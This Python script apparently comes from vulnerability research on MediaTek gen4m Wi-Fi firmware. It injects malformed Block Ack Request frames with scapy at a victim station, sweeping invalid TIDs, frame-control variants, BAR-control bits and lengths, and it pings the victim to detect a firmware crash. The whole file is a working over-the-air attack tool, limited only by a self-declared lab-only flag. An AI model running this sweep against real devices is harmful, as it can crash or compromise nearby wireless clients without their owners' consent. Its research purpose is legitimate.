#!/usr/bin/env python3
"""Lab-only BAR variant sweep for the MediaTek gen4m TID bounds probe.

Tests malformed/variant BAR encodings against a disposable victim associated
to a real AP, looking for a firmware-parser differential that still lets the
frame reach qmProcessBarFrame with a TID >= 8.

Use ONLY on a disposable victim and your own isolated AP.
"""
import argparse
import os
import struct
import subprocess
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import bar_poc           # noqa: E402
import rnr_poc as common # noqa: E402


def mac_bytes(mac):
    return bytes.fromhex(mac.replace(":", ""))


def make_frame(fc, ra, ta, bar_control, bar_info=0, extra=b"", total_len=20):
    frame = (struct.pack("<H", fc) + b"\x00\x00" + mac_bytes(ra) +
             mac_bytes(ta) + struct.pack("<HH", bar_control, bar_info) + extra)
    if total_len and len(frame) < total_len:
        frame += b"\x00" * (total_len - len(frame))
    elif total_len and len(frame) > total_len:
        frame = frame[:total_len]
    return frame


def make_variants():
    variants = []

    def add(name, fc, bc, info=0, extra=b"", total_len=20):
        variants.append({
            "name": name,
            "fc": fc,
            "bc": bc,
            "info": info,
            "extra": extra,
            "len": total_len,
        })

    # 1. Sweep all invalid TIDs 8..15 with a normal basic BAR.
    for tid in range(8, 16):
        add(f"tid{tid}_basic", 0x0084, (tid & 0xF) << 12)

    # 2. Frame-control high-byte / protocol-version variants.
    #    qmHandleRxPackets only checks (FC & 0xfc) == 0x84 on the low byte.
    for fc in (0x0184, 0x0284, 0x0384, 0x0484, 0x0884, 0x1084,
               0x2084, 0x4084, 0x8084, 0x4384, 0x0085, 0x0086, 0x0087):
        add(f"fc0x{fc:04x}_tid8", fc, 0x8000)

    # 3. BAR Control low-bit variants with TID_INFO still equal to 8.
    for low in (0x001, 0x002, 0x004, 0x006, 0x008, 0x00A, 0x00C,
                0x010, 0x020, 0x040, 0x080, 0x100, 0x200, 0x400, 0x800):
        add(f"bc0x{0x8000 | low:04x}_tid8", 0x0084, 0x8000 | low)

    # 4. Length variants (the host reads BAR Control at frame+0x10).
    for length in (16, 18, 20, 22, 24, 28, 32, 36):
        add(f"len{length}_tid8", 0x0084, 0x8000, total_len=length)

    # 5. Exploratory Multi-TID-shaped BARs. In a multi-TID BAR the upper
    #    BAR-control nibble commonly encodes a TID/count; the host still
    #    extracts it as a single TID. We try both short and 8-entry forms.
    add("mtid_short_tidinfo8", 0x0084, 0x8002, extra=b"\x00\x00", total_len=20)
    entries = b"".join(
        struct.pack("<H", ((tid & 0xF) << 12) | (0x100 + tid))
        for tid in range(8)
    )
    add("mtid_8entries", 0x0084, 0x8002, extra=entries, total_len=34)

    return variants


def ping_ok(ip):
    r = subprocess.run(["ping", "-c", "1", "-W", "1", ip],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    return r.returncode == 0


def main():
    ap = argparse.ArgumentParser(
        description="Lab-only sweep of BAR encoding variants against a "
                    "disposable victim")
    ap.add_argument("--lab-only", action="store_true",
                    help="REQUIRED acknowledgement that this is an isolated "
                         "lab with a disposable victim")
    ap.add_argument("--iface", default="wlan0", help="monitor/injection iface")
    ap.add_argument("--channel", type=lambda x: int(x, 0), default=11)
    ap.add_argument("--ra", required=True, help="victim STA MAC (BAR RA)")
    ap.add_argument("--ta", required=True,
                    help="AP BSSID (must match active pairwise WTBL entry)")
    ap.add_argument("--victim-ip", default=None,
                    help="optional victim LAN IP; pinged after every variant "
                         "to detect a crash/reboot and stop early")
    ap.add_argument("--count", type=int, default=10,
                    help="frames sent per variant (default: 10)")
    ap.add_argument("--inter", type=float, default=0.005,
                    help="delay between frames in a variant (default: 0.005)")
    ap.add_argument("--delay", type=float, default=0.2,
                    help="delay after each variant before ping check")
    ap.add_argument("--restore", action="store_true",
                    help="restore injection interface to managed mode")
    args = ap.parse_args()

    if not args.lab_only:
        print("[!] Refusing without --lab-only. Use only on a disposable "
              "victim and your own AP.", file=sys.stderr)
        return 2
    if os.geteuid() != 0:
        print("[-] Root is required to configure monitor mode.", file=sys.stderr)
        return 2

    ra = bar_poc.normalize_mac(args.ra, "RA")
    ta = bar_poc.normalize_mac(args.ta, "TA")
    if args.victim_ip and not ping_ok(args.victim_ip):
        print(f"[-] Victim {args.victim_ip} is not responding before test; "
              f"aborting.", file=sys.stderr)
        return 2

    try:
        from scapy.all import RadioTap, Raw, sendp
    except ImportError as e:
        print(f"[-] scapy is required: {e}", file=sys.stderr)
        return 2

    variants = make_variants()
    freq = bar_poc.gen.freq_for_channel(args.channel)

    common.check_monitor_support(args.iface)
    common.configure_interface(args.iface, args.channel)

    print(f"[*] Sweeping {len(variants)} BAR variants")
    print(f"[*] RA={ra}  TA={ta}  channel={args.channel}  count={args.count}")
    print("[*] Stop immediately if the victim reboots and pull pstore.")

    crashed = False
    try:
        for i, v in enumerate(variants, 1):
            frame = make_frame(v["fc"], ra, ta, v["bc"], v["info"],
                               v["extra"], v["len"])
            pkt = (RadioTap(present="Rate+Channel", Rate=2,
                            ChannelFrequency=freq, ChannelFlags=0x00A0) /
                   Raw(frame))
            print(f"\n[{i}/{len(variants)}] {v['name']}  "
                  f"len={len(frame)}  hex={frame.hex()}", flush=True)
            sendp(pkt, iface=args.iface, count=args.count, inter=args.inter,
                  verbose=False)
            print(f"    sent {args.count} frame(s)", flush=True)
            time.sleep(args.delay)

            if args.victim_ip:
                if not ping_ok(args.victim_ip):
                    time.sleep(1.0)
                    if not ping_ok(args.victim_ip):
                        print(f"[!] Victim {args.victim_ip} stopped responding "
                              f"after variant '{v['name']}' — likely crash.",
                              flush=True)
                        crashed = True
                        break
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user.", flush=True)
    finally:
        if args.restore:
            common.restore_interface(args.iface)
        else:
            print(f"[*] {args.iface} left in monitor mode.", flush=True)

    if not crashed:
        print("\n[*] Variant sweep finished without an observed crash.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
